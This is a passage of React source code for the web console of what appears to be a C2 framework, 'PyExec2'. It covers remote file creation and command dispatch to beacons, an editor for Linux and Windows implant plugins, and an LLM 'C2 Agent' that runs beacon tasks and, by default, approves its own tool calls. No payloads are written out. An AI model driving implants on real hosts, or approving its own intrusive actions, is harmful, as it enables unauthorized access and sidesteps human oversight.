      {createFileOpen && <div className="modal-back"><div className="modal file-create-modal"><div className="modal-head"><div><div className="eyebrow">CREATE REMOTE FILE</div><h2>新建文件</h2><p className="micro">在指定目录创建文本文件；同名文件会被覆盖。</p></div><button className="ghost" onClick={() => setCreateFileOpen(false)} disabled={createFileBusy}>关闭</button></div><div className="file-create-body"><label>目标目录 / 路径<input value={createFileDir} onChange={e => setCreateFileDir(e.target.value)} placeholder="例如 /tmp 或 ." /></label><label>文件名<input value={createFileName} onChange={e => setCreateFileName(e.target.value)} placeholder="例如 hello.txt" autoFocus /></label><div className="file-create-preview"><span>完整路径</span><code>{(() => { const dir = (createFileDir.trim() || '.').replace(/\/+$/, ''); const name = createFileName.trim().replace(/^\/+/, ''); return dir === '/' ? `/${name}` : `${dir}/${name}` })()}</code></div><label>文件内容<textarea className="file-create-content" value={createFileContent} onChange={e => setCreateFileContent(e.target.value)} placeholder="输入新文件内容…" spellCheck={false} /></label></div><div className="modal-actions"><button className="ghost" onClick={() => setCreateFileOpen(false)} disabled={createFileBusy}>取消</button><button className="primary" onClick={createTargetFile} disabled={createFileBusy || !createFileName.trim()}>{createFileBusy ? '创建中…' : '创建并写入'}</button></div></div></div>}
    </> : <div className="beacon-control-page">{controlPanel}</div>}
    {quickDialog && <div className="modal-back"><div className="modal quick-action-modal"><div className="modal-head"><div><div className="eyebrow">QUICK COMMAND / {quickDialog.command}</div><h2>{quickDialog.label}</h2><p className="dim">{quickDialog.description}</p></div><button className="ghost" onClick={() => setQuickDialog(null)}>关闭</button></div>
      <div className="quick-modal-body">
        {quickDialog.params?.length > 0 ? <div className="quick-param-list">{quickDialog.params.map(param => <label key={param.key}><div className="quick-param-label"><span>{param.label}</span><small>{param.hint}</small></div><input type={param.type || 'text'} value={quickValues[param.key] ?? ''} onChange={e => setQuickValues(prev => ({ ...prev, [param.key]: e.target.value }))} autoFocus={quickDialog.params[0]?.key === param.key} /></label>)}</div> : <div className="quick-no-params">该命令不需要参数，点击执行后将发送到当前 Beacon 命令窗口。</div>}
        <div className="quick-command-preview"><span>即将下发</span><code>{quickCommand}</code></div>
      </div>
      <div className="modal-actions"><button className="ghost" onClick={() => setQuickDialog(null)}>取消</button><button className="primary" onClick={executeQuick} disabled={busy}>执行并发送到命令窗口</button></div>
    </div></div>}
  </div>
}

function Plugins({ plugins, refresh }) {
  const [category, setCategory] = useState('linux')
  const [serverKind, setServerKind] = useState('server')
  const [selected, setSelected] = useState(null)
  const [source, setSource] = useState('')
  const [name, setName] = useState('')
  const [msg, setMsg] = useState('')
  const [createMode, setCreateMode] = useState('')
  const [newName, setNewName] = useState('')
  const [newCommand, setNewCommand] = useState('')
  const [createMsg, setCreateMsg] = useState('')
  const serverPlugins = plugins.filter(p => p.kind === 'server')
  const transportPlugins = plugins.filter(p => p.kind === 'transport')
  const list = category === 'server' ? [...serverPlugins, ...transportPlugins] : plugins.filter(p => p.kind === 'implant' && p.platform === category)
  const linuxCount = plugins.filter(p => p.kind === 'implant' && p.platform === 'linux').length
  const windowsCount = plugins.filter(p => p.kind === 'implant' && p.platform === 'windows').length
  const serverCount = serverPlugins.length
  const transportCount = transportPlugins.length
  const openByName = async (targetKind, targetName) => {
    const data = await action('plugin.show', { kind: targetKind, name: targetName })
    setSelected({ kind: targetKind, name: targetName }); setSource(data.source); setName(targetName); setMsg('')
  }
  const open = async (p) => openByName(p.kind, p.name)
  const save = async () => {
    try {
      await action('plugin.save', { kind: selected.kind, name, source })
      if (selected.name !== name) await action('plugin.delete', { kind: selected.kind, name: selected.name })
      setSelected({ kind: selected.kind, name })
      setMsg('已保存并热重载')
      await refresh()
    } catch (err) { setMsg(err.message) }
  }
  const switchCategory = (nextCategory) => {
    setCategory(nextCategory); setSelected(null); setSource(''); setName(''); setMsg('')
  }
  const startCreate = (mode) => {
    setCreateMode(mode); setNewName(''); setNewCommand(''); setCreateMsg('')
  }
  const createManual = async () => {
    if (!newName.trim()) { setCreateMsg('请输入插件名称'); return }
    const pluginKind = category === 'server' ? serverKind : 'implant'
    const prefix = category === 'linux' ? 'l' : category === 'windows' ? 'w' : ''
    let pluginName = newName.trim()
    if (pluginKind === 'implant' && !pluginName.includes('/')) pluginName = `${category}/${pluginName}`
    let command = newCommand.trim()
    if (pluginKind === 'implant' && command && !command.startsWith(prefix)) command = prefix + command
    try {
      const data = await action('plugin.create', { kind: pluginKind, name: pluginName, command, platform: category === 'server' ? 'all' : category })
      setCreateMode(''); setCreateMsg(''); await refresh(); await openByName(pluginKind, data.name)
      setMsg(`已创建 ${category === 'server' ? '服务端' : category === 'linux' ? 'Linux' : 'Windows'} 插件：${data.name}`)
    } catch (err) { setCreateMsg(err.message) }
  }
  return <div className="page">
    <header className="page-head"><div><div className="eyebrow">PLUGIN STUDIO</div><h1>插件</h1><p>Linux / Windows 植入插件分区管理；服务端与传输插件统一在服务端分类中展示，支持人工创建、编辑和热重载。</p></div><button className="ghost" onClick={refresh}>刷新目录</button></header>
    {msg && <Banner text={msg} />}
    <div className="plugin-layout">
      <Panel title="插件目录" eyebrow="CATALOG">
        <div className="plugin-kind-tabs platform-tabs">
          <button className={`plugin-kind-tab ${category === 'linux' ? 'active' : ''}`} onClick={() => switchCategory('linux')}><span>Linux 插件</span><small>{linuxCount}</small></button>
          <button className={`plugin-kind-tab ${category === 'windows' ? 'active' : ''}`} onClick={() => switchCategory('windows')}><span>Windows 插件</span><small>{windowsCount}</small></button>
          <button className={`plugin-kind-tab server-tab ${category === 'server' ? 'active' : ''}`} onClick={() => switchCategory('server')}><span>服务端 / 传输</span><small>{serverCount + transportCount}</small></button>
        </div>
        <div className="plugin-actions">
          <button className="primary" onClick={() => startCreate('manual')}>＋ 新建插件</button>
        </div>
        <div className="plugin-category-note">{category === 'linux' ? '仅显示 Linux 植入插件' : category === 'windows' ? '仅显示 Windows 植入插件' : `服务端 ${serverCount} 个 · 传输 ${transportCount} 个`} · 共 {list.length} 个</div>
        <div className="plugin-list">{list.map(p => <button key={`${p.kind}:${p.name}`} className={`plugin-row ${selected?.name === p.name && selected?.kind === p.kind ? 'active' : ''}`} onClick={() => open(p)}><span className="plugin-kind">{p.kind === 'server' ? '服务端' : p.kind === 'transport' ? '传输' : p.platform === 'linux' ? 'Linux' : p.platform === 'windows' ? 'Windows' : '植入'}</span><strong>{p.display_name || p.name}</strong><code>{p.commands?.join(', ') || p.name}</code>{p.error && <small className="error">{p.error}</small>}</button>)}{!list.length && <div className="empty">当前分类暂无插件</div>}</div>
      </Panel>
      <Panel title={selected ? `${selected.kind} / ${selected.name}` : '插件源码'} eyebrow="EDITOR">{selected ? <><input className="plugin-name" value={name} onChange={e => setName(e.target.value)} /><PythonEditor value={source} onChange={setSource} className="plugin-editor-syntax" height="600px" /><div className="modal-actions"><button className="ghost" onClick={() => open(selected)}>还原</button><button className="primary" onClick={save}>保存并热重载</button></div></> : <div className="empty">选择左侧插件查看源码，或点击“新建插件”。</div>}</Panel>
    </div>
    {createMode && <div className="modal-back"><div className="modal plugin-create-modal"><div className="modal-head"><div><div className="eyebrow">PLUGIN TEMPLATE</div><h2>新建{category === 'linux' ? 'Linux 插件' : category === 'windows' ? 'Windows 插件' : serverKind === 'transport' ? '传输插件' : '服务端插件'}</h2></div><button className="ghost" onClick={() => setCreateMode('')}>关闭</button></div>
      <div className="create-form">
        {category === 'server' && <label><span>插件类型</span><select value={serverKind} onChange={e => setServerKind(e.target.value)}><option value="server">服务端插件</option><option value="transport">传输插件</option></select></label>}
        <label><span>插件名称</span><input value={newName} onChange={e => setNewName(e.target.value)} placeholder={category === 'server' ? (serverKind === 'transport' ? '例如 my_transport' : '例如 my_server_plugin') : '例如 my_command'} /></label>
        <label><span>基础命令名（可选，自动加 l/w 前缀）</span><input value={newCommand} onChange={e => setNewCommand(e.target.value)} placeholder={category === 'server' ? '例如 server.my_command' : '例如 cd'} /></label>
        {createMsg && <div className="create-msg">{createMsg}</div>}
        <div className="modal-actions"><button className="ghost" onClick={() => setCreateMode('')}>取消</button><button className="primary" onClick={createManual}>创建模板并打开</button></div>
      </div>
    </div></div>}
  </div>
}

const AI_GUIDE_DEFAULT = {
  SERVER_URL: 'http://127.0.0.1:61324', SERVER_SCHEME: 'http', SERVER_HOST: '127.0.0.1', SERVER_PORT: '61324',
  LOCAL_WEB_URL: 'http://127.0.0.1:61323', PROJECT_DIR: '.', AI_CLIENT: 'clients/ai/client_ai.py',
  HUMAN_TOKEN: '<Human Token>', AI_WORKER_TOKEN: '<AI Worker Token>', AI_APPROVAL_TOKEN: '<AI Approval Token>',
}

const AI_GUIDE_CONTEXT_FIELDS = [
  ['server_url', '服务端控制 API', 'http://127.0.0.1:61324'],
  ['local_web_url', '本地 Web 客户端', 'http://127.0.0.1:61323'],
  ['project_dir', '项目目录', '客户端自动获取，获取不到时手填'],
  ['ai_client', 'AI 客户端路径', 'clients/ai/client_ai.py'],
  ['human_token', 'Human Token', '填写 Human Token'],
  ['ai_worker_token', 'AI Worker Token', '填写 AI Worker Token'],
  ['ai_approval_token', 'AI Approval Token', '填写 AI Approval Token'],
]

function loadGuideOverrides() {
  try { return JSON.parse(localStorage.getItem('pyexec_ai_guide_context') || '{}') || {} } catch { return {} }
}

function renderAIGuide(template, context) {
  const values = { ...AI_GUIDE_DEFAULT }
  for (const [key, value] of Object.entries(context || {})) values[key.toUpperCase()] = String(value ?? '')
  return String(template || AI_GUIDE_TEXT).replace(/\{\{([A-Z0-9_]+)\}\}/g, (match, key) => values[key] ?? match)
}

function AIGuide() {
  const [context, setContext] = useState(null)
  const [overrides, setOverrides] = useState(loadGuideOverrides)
  const [loadMsg, setLoadMsg] = useState('')
  const [template, setTemplate] = useState(() => localStorage.getItem('pyexec_ai_guide_template') || AI_GUIDE_TEXT)
  const [draft, setDraft] = useState(template)
  const [editing, setEditing] = useState(false)
  const [markdownMode, setMarkdownMode] = useState(true)
  const [saveMsg, setSaveMsg] = useState('')
  useEffect(() => {
    fetch('/api/ai-guide-context', { headers: { 'X-Client-Key': sessionStorage.getItem('pyexec_token') || '' } })
      .then(r => { if (!r.ok) throw new Error(`HTTP ${r.status}`); return r.json() })
      .then(setContext)
      .catch(err => setLoadMsg(err.message))
  }, [])
  const mergedContext = useMemo(() => {
    const merged = { ...AI_GUIDE_DEFAULT, ...(context || {}), ...overrides }
    try {
      const url = new URL(String(merged.server_url || merged.SERVER_URL || ''))
      merged.server_scheme = url.protocol.replace(':', '') || merged.server_scheme
      merged.server_host = url.hostname || merged.server_host
      merged.server_port = url.port || (url.protocol === 'https:' ? '443' : '80')
    } catch { /* keep manually provided values */ }
    return merged
  }, [context, overrides])
  const text = useMemo(() => renderAIGuide(template, mergedContext), [template, mergedContext])
  const markdownText = useMemo(() => text.replace(/^([一二三四五六七八九十]+、.*)$/gm, '## $1'), [text])
  const updateGuideContext = (key, value) => {
    const next = { ...overrides, [key]: value }
    setOverrides(next)
    localStorage.setItem('pyexec_ai_guide_context', JSON.stringify(next))
  }
  const guideValue = (key) => String(overrides[key] ?? context?.[key] ?? AI_GUIDE_DEFAULT[key.toUpperCase()] ?? '')
  const clearGuideOverrides = () => { setOverrides({}); localStorage.removeItem('pyexec_ai_guide_context'); setSaveMsg('已清空手填动态值，重新使用客户端自动获取值') }
  const startEdit = () => { setDraft(template); setEditing(true); setMarkdownMode(false); setSaveMsg('') }
  const saveEdit = () => { setTemplate(draft); localStorage.setItem('pyexec_ai_guide_template', draft); setEditing(false); setSaveMsg('教程模板已保存') }
  const cancelEdit = () => { setDraft(template); setEditing(false) }
  const resetTemplate = () => { setDraft(AI_GUIDE_TEXT); setTemplate(AI_GUIDE_TEXT); localStorage.removeItem('pyexec_ai_guide_template'); setSaveMsg('已恢复默认教程') }
  return <div className="page ai-guide-page">
    <header className="page-head"><div><div className="eyebrow">AI INTEGRATION MANUAL</div><h1>AI 教程<span>_</span></h1><p>自动填入当前服务端地址和端口；Token 不会由接口返回，请在下方手动填写。</p>{loadMsg && <span className="hint">动态上下文加载失败：{loadMsg}</span>}{saveMsg && <span className="hint">{saveMsg}</span>}</div>
      <div className="ai-guide-actions">{editing ? <><button className="ghost" onClick={resetTemplate}>恢复默认</button><button className="ghost" onClick={cancelEdit}>取消</button><button className="primary" onClick={saveEdit}>保存教程</button></> : <><button className="ghost" onClick={() => setMarkdownMode(prev => !prev)}>{markdownMode ? '显示原文' : 'Markdown 渲染'}</button><button className="ghost" onClick={startEdit}>编辑教程</button><CopyButton text={text}>复制 AI 教程</CopyButton></>}</div>
    </header>
    <Panel title="动态上下文" eyebrow="AUTO FILL / MANUAL OVERRIDE" right={<button className="ghost" onClick={clearGuideOverrides}>清空手填值</button>}>
      <div className="ai-guide-context-panel">
        <div className="ai-guide-context-hint">服务端地址和端口会自动填入；三类 Token 出于安全原因不会自动返回，请在此手动填写。修改会保存到本机浏览器。</div>
        <div className="ai-guide-context-grid">
          {AI_GUIDE_CONTEXT_FIELDS.map(([key, label, placeholder]) => <label key={key}><span>{label}</span><input value={guideValue(key)} onChange={e => updateGuideContext(key, e.target.value)} placeholder={placeholder} autoComplete="off" spellCheck={false} /></label>)}
        </div>
      </div>
    </Panel>
    <Panel title={editing ? 'AI 对接手册（编辑模板）' : 'AI 对接手册'} eyebrow={editing ? 'TEMPLATE EDITOR / PLACEHOLDERS' : 'COPY-READY PROMPT / DYNAMIC CONTEXT'}>
      {editing ? <><textarea className="ai-guide-editor" value={draft} onChange={e => setDraft(e.target.value)} spellCheck={false} /><div className="ai-guide-placeholder-hint">{`编辑模式只显示原文和占位符：{{SERVER_URL}} {{SERVER_SCHEME}} {{SERVER_HOST}} {{SERVER_PORT}} {{LOCAL_WEB_URL}} {{PROJECT_DIR}} {{AI_CLIENT}} {{HUMAN_TOKEN}} {{AI_WORKER_TOKEN}} {{AI_APPROVAL_TOKEN}}。保存后自动替换。`}</div></> : markdownMode ? <div className="ai-guide-markdown"><ReactMarkdown remarkPlugins={[remarkGfm, remarkBreaks]} components={{ a: ({ node, ...props }) => <a {...props} target="_blank" rel="noreferrer" /> }}>{markdownText}</ReactMarkdown></div> : <pre className="ai-guide-text">{text}</pre>}
    </Panel>
  </div>
}


const AGENT_WELCOME = { role: 'assistant', content: 'AI Agent 已就绪。我可以调用 PyExec2 的 Action 查看 Beacon、执行任务、处理分片文件、管理分组和执行审批。' }

function AIAgent({ onOpenApprovals }) {
  const [config, setConfig] = useState(null)
  const [memory, setMemory] = useState([])
  const [loading, setLoading] = useState(true)
  const [error, setError] = useState('')
  const [baseUrl, setBaseUrl] = useState('https://api.deepseek.com')
  const [apiKey, setApiKey] = useState('')
  const [model, setModel] = useState('deepseek-flash')
  const [thinking, setThinking] = useState('max')
  const [rolePrompt, setRolePrompt] = useState('你是 PyExec2 的内置 C2 Agent。优先使用只读操作确认状态；执行写操作前说明目的；以实际工具返回结果为准，不要编造。')
  const [compatMode, setCompatMode] = useState('openai')
  const [models, setModels] = useState([])
  const [modelBusy, setModelBusy] = useState(false)
  const [testBusy, setTestBusy] = useState(false)
  const [testResult, setTestResult] = useState(null)
  const [chatMarkdown, setChatMarkdown] = useState(true)
  const [approvalMode, setApprovalMode] = useState('ai')
  const [queue, setQueue] = useState([])
  const [pendingApproval, setPendingApproval] = useState(null)
  const [serverApprovalWait, setServerApprovalWait] = useState(null)
  const [liveStatus, setLiveStatus] = useState('')
  const [liveEvents, setLiveEvents] = useState([])
  const queueRef = useRef([])
  const busyRef = useRef(false)
  const runSeqRef = useRef(0)
  const currentRunIdRef = useRef('')
  const abortRef = useRef(null)
  const messagesRef = useRef([])
  const chatLogRef = useRef(null)
  const traceRef = useRef(null)
  const chatFollowRef = useRef(true)
  const traceFollowRef = useRef(true)
  const chatLastTopRef = useRef(0)
  const traceLastTopRef = useRef(0)
  const [memoryModalOpen, setMemoryModalOpen] = useState(false)
  const [memoryModalItem, setMemoryModalItem] = useState(null)
  const [memoryTitle, setMemoryTitle] = useState('')
  const [memoryContent, setMemoryContent] = useState('')
  const [memoryBusy, setMemoryBusy] = useState(false)
  const [messages, setMessages] = useState([AGENT_WELCOME])
  const [input, setInput] = useState('')
  const [busy, setBusy] = useState(false)
  const [configMsg, setConfigMsg] = useState('')
  const [settingsOpen, setSettingsOpen] = useState(false)
  const [resetOpen, setResetOpen] = useState(false)
  const [resetBusy, setResetBusy] = useState(false)
  const [skillNotes, setSkillNotes] = useState([])
  const authHeaders = () => ({ 'X-Client-Key': sessionStorage.getItem('pyexec_token') || '' })
  const localJson = async (url, options = {}) => {
    const res = await fetch(url, { ...options, headers: { ...authHeaders(), ...(options.headers || {}) } })
    const data = await res.json().catch(() => ({}))
    if (!res.ok) throw new Error(data.error || `HTTP ${res.status}`)
    return data
  }
  const loadAgent = async () => {
    setLoading(true); setError(''); setConfig(null)
    try {
      // Config must load independently: a missing notebook/memory endpoint must
      // never send the user back to the API-key setup screen.
      const c = await localJson('/api/ai-agent/config')
      setConfig(c)
      setBaseUrl(c.base_url || 'https://api.deepseek.com'); setModel(c.model || 'deepseek-flash'); setThinking(c.thinking || 'max'); setCompatMode(c.compat_mode === 'claude' ? 'claude' : 'openai'); setApprovalMode(['human','ai'].includes(c.approval_mode) ? c.approval_mode : 'ai'); setRolePrompt(c.role_prompt || '')
      try { const m = await localJson('/api/ai-agent/memory'); setMemory(m.items || []) } catch { setMemory([]) }
      try { const n = await localJson('/api/notebooks'); setSkillNotes((n.items || []).filter(item => item.category === 'redteam')) } catch { setSkillNotes([]) }
    } catch (err) { setError(err.message); setConfig(null) } finally { setLoading(false) }
  }
  useEffect(() => { loadAgent() }, [])
  useEffect(() => { messagesRef.current = messages }, [messages])
  const appendChatMessage = (message) => { const next = [...messagesRef.current, message]; messagesRef.current = next; setMessages(next) }
  const isNearBottom = (element, threshold = 24) => !!element && element.scrollHeight - element.scrollTop - element.clientHeight <= threshold
  const updateFollowState = (event, followRef, lastTopRef) => {
    const element = event.currentTarget
    const top = element.scrollTop
    if (top < lastTopRef.current - 1) followRef.current = false
    else if (isNearBottom(element)) followRef.current = true
    lastTopRef.current = top
  }
  const onChatScroll = (event) => updateFollowState(event, chatFollowRef, chatLastTopRef)
  const onTraceScroll = (event) => updateFollowState(event, traceFollowRef, traceLastTopRef)
  useEffect(() => {
    const element = chatLogRef.current
    if (!element || !chatFollowRef.current) return
    requestAnimationFrame(() => { if (chatFollowRef.current) element.scrollTop = element.scrollHeight })
  }, [messages, liveStatus, busy])
  useEffect(() => {
    const element = traceRef.current
    if (!element || !traceFollowRef.current) return
    requestAnimationFrame(() => { if (traceFollowRef.current) element.scrollTop = element.scrollHeight })
  }, [messages, liveEvents, liveStatus])
  const saveConfig = async () => {
    setConfigMsg('')
    try {
      const saved = await localJson('/api/ai-agent/config', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ base_url: baseUrl.trim() || 'https://api.deepseek.com', api_key: apiKey, model, thinking, compat_mode: compatMode, approval_mode: approvalMode, role_prompt: rolePrompt }) })
      setConfig(saved); setApiKey(''); setConfigMsg('设置已保存')
    } catch (err) { setConfigMsg(err.message) }
  }
  const fetchModels = async () => {
    if (!baseUrl.trim()) { setConfigMsg('请先填写 Base URL'); return }
    setModelBusy(true); setConfigMsg('')
    try {
      const data = await localJson('/api/ai-agent/models', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ base_url: baseUrl.trim(), api_key: apiKey, compat_mode: compatMode }) })
      const list = data.models || []
      setModels(list)
      if (list.length && !list.includes(model)) setModel(list[0])
      setConfigMsg(list.length ? `自动获取到 ${list.length} 个模型` : '接口没有返回模型列表')
    } catch (err) { setConfigMsg(err.message) } finally { setModelBusy(false) }
  }
  const testConnection = async () => {
    if (!baseUrl.trim()) { setConfigMsg('请先填写 Base URL'); return }
    setTestBusy(true); setTestResult(null); setConfigMsg('')
    try {
      const data = await localJson('/api/ai-agent/test', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ base_url: baseUrl.trim() || 'https://api.deepseek.com', api_key: apiKey, model, thinking, compat_mode: compatMode, approval_mode: approvalMode, role_prompt: rolePrompt }) })
      setTestResult(data)
      setConfigMsg(data.connected ? 'AI 真实回复验证通过' : 'AI 已回复，但没有回复“连接成功”')
    } catch (err) {
      setTestResult({ ok: false, connected: false, error: err.message })
      setConfigMsg(err.message)
    } finally { setTestBusy(false) }
  }
  const openMemoryModal = (item = null) => {
    setMemoryModalItem(item); setMemoryTitle(item?.title || ''); setMemoryContent(item?.content || ''); setMemoryModalOpen(true); setConfigMsg('')
  }
  const openMemoryManager = () => {
    const first = memory[0] || null
    openMemoryModal(first)
  }
  const newMemory = () => { setMemoryModalItem(null); setMemoryTitle(''); setMemoryContent(''); setConfigMsg('') }
  const saveMemoryModal = async () => {
    if (!memoryContent.trim()) { setConfigMsg('记忆内容不能为空'); return }
    setMemoryBusy(true); setConfigMsg('')
    try {
      const body = { title: memoryTitle.trim(), content: memoryContent.trim() }
      let savedItem
      if (memoryModalItem) {
        const saved = await localJson(`/api/ai-agent/memory/${memoryModalItem.id}`, { method: 'PUT', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(body) })
        savedItem = saved.item
        setMemory(prev => prev.map(row => row.id === memoryModalItem.id ? savedItem : row))
      } else {
        const saved = await localJson('/api/ai-agent/memory', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(body) })
        savedItem = saved.item
        setMemory(prev => [...prev, savedItem].slice(-200))
      }
      setMemoryModalItem(savedItem); setMemoryTitle(savedItem.title || ''); setMemoryContent(savedItem.content || '')
      setConfigMsg(memoryModalItem ? '记忆已更新' : '记忆已添加')
    } catch (err) { setConfigMsg(err.message) } finally { setMemoryBusy(false) }
  }
  const deleteMemory = async (item) => {
    try {
      await localJson(`/api/ai-agent/memory/${item.id}`, { method: 'DELETE' })
      const remaining = memory.filter(row => row.id !== item.id)
      setMemory(remaining)
      if (memoryModalItem?.id === item.id) openMemoryModal(remaining[0] || null)
      setConfigMsg('记忆已删除')
    } catch (err) { setConfigMsg(err.message) }
  }
  const toggleSkill = async (note) => {
    try {
      const saved = await localJson(`/api/notebooks/${note.id}`, { method: 'PUT', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ ai_skill: !note.ai_skill }) })
      setSkillNotes(prev => prev.map(item => item.id === note.id ? saved.item : item))
      setConfigMsg(saved.item.ai_skill ? 'Skill 已启用' : 'Skill 已停用')
    } catch (err) { setConfigMsg(err.message) }
  }
  const resetConfig = async () => {
    setResetBusy(true); setConfigMsg('')
    try {
      const data = await localJson('/api/ai-agent/config/reset', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: '{}' })
      setConfig(data); setApiKey(''); setBaseUrl(data.base_url || 'https://api.deepseek.com'); setModel(data.model || 'deepseek-flash'); setThinking(data.thinking || 'max'); setCompatMode(data.compat_mode === 'claude' ? 'claude' : 'openai'); setRolePrompt(data.role_prompt || ''); setTestResult(null); setModels([]); setApprovalMode('ai'); setSettingsOpen(false); setResetOpen(false)
    } catch (err) { setConfigMsg(err.message) } finally { setResetBusy(false) }
  }
  const finishRun = (seq, processQueue = true) => {
    if (seq !== runSeqRef.current) return
    busyRef.current = false; setBusy(false); setLiveStatus(''); setServerApprovalWait(null); currentRunIdRef.current = ''; abortRef.current = null
    if (processQueue && queueRef.current.length) {
      const next = queueRef.current.shift(); setQueue([...queueRef.current])
      setTimeout(() => startChat(next.text), 0)
    }
  }
  const handleStreamEvent = (event, seq) => {
    if (seq !== runSeqRef.current) return
    if (event.type === 'status') { setLiveStatus(event.text || 'AI 正在思考…'); return }
    if (event.type === 'thinking') {
      setLiveEvents(prev => [...prev, { kind: 'thinking', id: `think-${Date.now()}-${prev.length}`, label: 'AI 思考', content: event.text || '', thinking: '' }])
      setLiveStatus('AI 正在思考…')
      return
    }
    if (event.type === 'assistant_partial') {
      setLiveEvents(prev => [...prev, { kind: 'output', id: `partial-${Date.now()}-${prev.length}`, label: 'AI 输出', content: event.text || '', thinking: '' }])
      return
    }
    if (event.type === 'approval_wait') {
      setServerApprovalWait(event.approval || {})
      setLiveEvents(prev => [...prev, { kind: 'system', id: `approval-wait-${event.approval?.id || Date.now()}`, label: '等待人工审批', content: `审批请求：${event.approval?.action || '-'}\n审批 ID：${event.approval?.id || '-'}\n\nAI 已暂停执行，等待你在“审批”页面放行。放行后会自动继续执行并把结果返回给 AI。`, thinking: '' }])
      setLiveStatus(`等待人工审批：${event.approval?.id || ''}`)
      return
    }
    if (event.type === 'approval_resolved') {
      setServerApprovalWait(null)
      const approvedNow = event.approval?.status === 'approved'
      const suggestion = event.approval?.suggestion ? `\n\n人工建议：${event.approval.suggestion}` : ''
      setLiveEvents(prev => [...prev, { kind: 'system', id: `approval-done-${Date.now()}-${prev.length}`, label: approvedNow ? '审批已通过' : '审批已拒绝', content: approvedNow ? '人工已放行，工具正在执行，执行结果将返回给 AI 并继续原流程。' : `人工已拒绝该工具调用，拒绝建议已作为工具输出返回给 AI，AI 将据此重新规划。${suggestion}`, thinking: '' }])
      setLiveStatus(approvedNow ? '审批已通过，工具执行中…' : '审批已拒绝，AI 正在调整…')
      return
    }
    if (event.type === 'tool_call') {
      setLiveEvents(prev => [...prev, { kind: 'tool', id: event.id || `tool-${Date.now()}-${prev.length}`, label: event.approved === false ? '等待审批的工具' : '执行命令', trace: { tool: event.name, args: event.args, result: null } }])
      setLiveStatus(event.approved === false ? '等待人工审批工具调用…' : '正在执行工具…')
      return
    }
    if (event.type === 'tool_result') {
      setLiveEvents(prev => prev.map(item => item.kind === 'tool' && item.id === event.id ? { ...item, label: '执行命令', trace: { ...(item.trace || {}), result: event.result } } : item))
      setLiveStatus('工具结果已返回，AI 继续思考…')
      return
    }
    if (event.type === 'done') {
      const data = event.result || {}
      if (data.awaiting_approval) {
        setPendingApproval({ runId: data.run_id, tools: data.pending_tools || [], thinking: data.thinking || '', trace: data.trace || [] })
        setLiveStatus('等待人工审批工具调用…')
        return
      }
      if (data.aborted) {
        appendChatMessage({ role: 'assistant', system: true, content: '⛔ 当前 AI 对话已急停；服务端等待队列已清空，已下发任务不受影响。' })
        setLiveEvents([]); finishRun(seq, false); return
      }
      if (!data.ok) {
        setError(data.error || 'AI 请求失败'); setLiveEvents([]); finishRun(seq, true); return
      }
      appendChatMessage({ role: 'assistant', content: data.reply || '（没有返回文本）', trace: data.trace || [], thinking: data.thinking || '' })
      if (typeof data.memory_count === 'number') setConfig(prev => prev ? { ...prev, memory_count: data.memory_count } : prev)
      setLiveEvents([]); finishRun(seq, true)
    }
  }
  const consumeStream = async (url, body, seq) => {
    const controller = abortRef.current
    const res = await fetch(url, { method: 'POST', headers: { ...authHeaders(), 'Content-Type': 'application/json' }, body: JSON.stringify(body), signal: controller?.signal })
    if (!res.ok) {
      const detail = await res.json().catch(() => ({}))
      throw new Error(detail.error || `HTTP ${res.status}`)
    }
    const reader = res.body.getReader()
    const decoder = new TextDecoder()
    let buffer = ''
    while (true) {
      const { done, value } = await reader.read()
      if (done) break
      buffer += decoder.decode(value, { stream: true })
      let boundary
      while ((boundary = buffer.indexOf('\n\n')) >= 0) {
        const block = buffer.slice(0, boundary); buffer = buffer.slice(boundary + 2)
        const payload = block.split('\n').filter(line => line.startsWith('data:')).map(line => line.slice(5).trim()).join('\n')
        if (!payload) continue
        let event
        try { event = JSON.parse(payload) } catch { continue }
        handleStreamEvent(event, seq)
        if (event.type === 'done') return
      }
    }
  }
  const startChat = async (text) => {
    const seq = ++runSeqRef.current
    busyRef.current = true; setBusy(true); setLiveStatus('AI 正在连接模型…'); setLiveEvents([]); setServerApprovalWait(null); setError('')
    const next = [...messagesRef.current, { role: 'user', content: text }]
    messagesRef.current = next; setMessages(next)
    const runId = (crypto.randomUUID ? crypto.randomUUID() : `run_${Date.now()}_${Math.random().toString(16).slice(2)}`)
    currentRunIdRef.current = runId
    abortRef.current = new AbortController()
    try {
      await consumeStream('/api/ai-agent/stream', { run_id: runId, messages: next.filter(m => m.role === 'user' || m.role === 'assistant').map(m => ({ role: m.role, content: m.content })) }, seq)
    } catch (err) {
      if (seq !== runSeqRef.current || err.name === 'AbortError') return
      setError(err.message); setLiveEvents([]); finishRun(seq, true)
    }
  }
  const handleContinue = async (approved) => {
    if (!pendingApproval) return
    const seq = runSeqRef.current
    const runId = pendingApproval.runId
    setPendingApproval(null); setLiveStatus(approved ? '人工已放行，AI 继续执行…' : '人工已拒绝，AI 正在调整…')
    try {
      await consumeStream('/api/ai-agent/stream/continue', { run_id: runId, approved }, seq)
    } catch (err) { setError(err.message); setLiveEvents([]); finishRun(seq, true) }
  }
  const stopAgent = async (announce = true, clearQueue = true) => {
    runSeqRef.current += 1
    const runId = currentRunIdRef.current
    if (clearQueue) { queueRef.current = []; setQueue([]) }
    setPendingApproval(null); setServerApprovalWait(null)
    abortRef.current?.abort(); abortRef.current = null; busyRef.current = false; setBusy(false); setLiveStatus(''); setLiveEvents([]); currentRunIdRef.current = ''
    if (runId) {
      try { await localJson('/api/ai-agent/stop', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ run_id: runId }) }) } catch { /* already aborted */ }
    }
    if (announce) appendChatMessage({ role: 'assistant', system: true, content: '⛔ 已急停当前 AI 对话；服务端等待队列已清空，已下发任务不受影响。' })
  }
  const enqueueMessage = (text) => {
    const item = { id: `queue_${Date.now()}_${Math.random().toString(16).slice(2)}`, text }
    queueRef.current.push(item); setQueue([...queueRef.current])
  }
  const updateQueueText = (id, text) => {
    queueRef.current = queueRef.current.map(item => item.id === id ? { ...item, text } : item)
    setQueue([...queueRef.current])
  }
  const deleteQueueItem = (id) => {
    queueRef.current = queueRef.current.filter(item => item.id !== id)
